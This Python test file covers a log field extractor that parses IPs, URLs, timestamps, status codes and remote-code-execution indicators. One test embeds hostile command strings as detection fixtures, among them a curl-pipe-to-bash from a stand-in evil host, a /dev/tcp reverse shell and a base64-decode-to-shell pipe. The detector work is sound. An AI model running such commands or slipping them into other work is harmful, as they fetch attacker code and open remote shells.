from logscope.extractors import extract_fields

def test_extracts_common_indicators():
    timestamp, level, fields = extract_fields(
        "2026-12-01T08:30:00Z WARNING login from 192.0.2.10 https://example.com/a admin@example.com"
    )
    assert timestamp == "2026-12-01T08:30:00Z"
    assert level == "WARNING"
    assert "192.0.2.10" in fields["ip_addresses"]
    assert "https://example.com/a" in fields["urls"]
    assert "admin@example.com" in fields["emails"]

def test_ipv4_validation_and_ports():
    _, _, fields = extract_fields(
        "bad 999.999.999.999 and 256.1.1.1 good 10.0.0.1:8080 badport 10.0.0.2:99999"
    )
    assert fields["ip_addresses"] == ["10.0.0.1", "10.0.0.2"]
    assert fields["ipv4_addresses"] == ["10.0.0.1", "10.0.0.2"]
    assert fields["ipv6_addresses"] == []
    assert fields["ip_ports"] == ["10.0.0.1:8080"]

def test_ipv6_addresses_and_ports():
    _, _, fields = extract_fields(
        "peers ::1 2001:db8::1 fe80::1%eth0 ::ffff:192.0.2.99 [2001:db8::2]:443"
    )
    for addr in ["::1", "2001:db8::1", "fe80::1%eth0", "::ffff:192.0.2.99", "2001:db8::2"]:
        assert addr in fields["ipv6_addresses"], addr
        assert addr in fields["ip_addresses"], addr
    assert "[2001:db8::2]:443" in fields["ip_ports"]

def test_mac_and_time_are_not_ipv6():
    _, _, fields = extract_fields("at 08:30:00 from AA:BB:CC:DD:EE:FF")
    assert fields["mac_addresses"] == ["AA:BB:CC:DD:EE:FF"]
    assert fields["ipv6_addresses"] == []

def test_timestamp_formats():
    cases = [
        ("2026-12-01T08:30:00.123+08:00 INFO x", "2026-12-01T08:30:00.123+08:00"),
        ("Dec  1 08:30:00 host sshd: failed", "Dec  1 08:30:00"),
        ('01/Dec/2026:08:30:00 +0800 "GET / HTTP/1.1" 200', "01/Dec/2026:08:30:00 +0800"),
        ("12/01/2026 08:30:00 INFO x", "12/01/2026 08:30:00"),
        ("08:30:00.123 INFO x", "08:30:00.123"),
        ("ts=1735689600 INFO x", "1735689600"),
        ("ts=1735689600000 INFO x", "1735689600000"),
        ("2026-12-01 INFO x", "2026-12-01"),
    ]
    for line, expected in cases:
        timestamp, _, fields = extract_fields(line)
        assert timestamp == expected, line
        assert expected in fields["timestamps"], line

def test_url_trimming_and_params():
    _, _, fields = extract_fields(
        "(see https://example.com/path_(foo)), and https://a.example/x?a=1&b=2; "
        "plus ftp://files.example/pub/file.txt?empty="
    )
    assert "https://example.com/path_(foo)" in fields["urls"]
    assert "https://a.example/x?a=1&b=2" in fields["urls"]
    assert "ftp://files.example/pub/file.txt?empty=" in fields["urls"]
    assert fields["url_params"] == ["a=1", "b=2", "empty="]
    assert fields["url_param_keys"] == ["a", "b", "empty"]

def test_http_status_codes():
    _, _, fields = extract_fields(
        'HTTP/1.1 404 Not Found status=500 code: 403 resp 503 "GET /x HTTP/1.1" 200 12'
    )
    assert fields["http_status_codes"] == ["404", "500", "403", "503", "200"]
    _, _, plain = extract_fields("sshd[123]: processed 200 items, count=42")
    assert plain["http_status_codes"] == []

def test_error_codes():
    _, _, fields = extract_fields(
        "failed errno=EACCES error_code=0xC0000005 ERR_TIMEOUT E1001 exit code 127"
    )
    for code in ["EACCES", "0xC0000005", "ERR_TIMEOUT", "E1001", "127"]:
        assert code in fields["error_codes"], code

def test_rce_indicators():
    cases = [
        ("curl -s http://evil.example/x.sh | bash", "pipe_to_shell"),
        ("GET /?cmd=$(id) HTTP/1.1", "command_substitution"),
        ("powershell.exe -EncodedCommand dABlAHgAZQ==", "powershell_exec"),
        ("bash -i >& /dev/tcp/10.0.0.2/4444 0>&1", "reverse_shell"),
        ('python3 -c "import os"', "interpreter_exec"),
        ("running eval(user_input)", "eval_exec"),
        ("echo aGVsbG8= | base64 -d | sh", "decode_exec"),
        ("setup; curl http://evil.example/x", "shell_chain"),
    ]
    for line, label in cases:
        _, _, fields = extract_fields(line)
        assert label in fields["rce_indicators"], line

def test_rce_indicators_absent_on_normal_line():
    _, _, fields = extract_fields("normal INFO all good, user bob logged in; session id=42")
    assert fields["rce_indicators"] == []

def test_common_identifiers():
    _, _, fields = extract_fields(
        "GET /a CVE-2024-12345 uuid 550e8400-e29b-41d4-a716-446655440000 mac AA:BB:CC:DD:EE:FF"
    )
    assert fields["http_methods"] == ["GET"]
    assert fields["cve_ids"] == ["CVE-2024-12345"]
    assert fields["uuids"] == ["550e8400-e29b-41d4-a716-446655440000"]
    assert fields["mac_addresses"] == ["AA:BB:CC:DD:EE:FF"]

def test_level_aliases():
    _, level, _ = extract_fields("FATAL database down")
    assert level == "CRITICAL"
    _, level, _ = extract_fields("SEVERE database down")
    assert level == "ERROR"
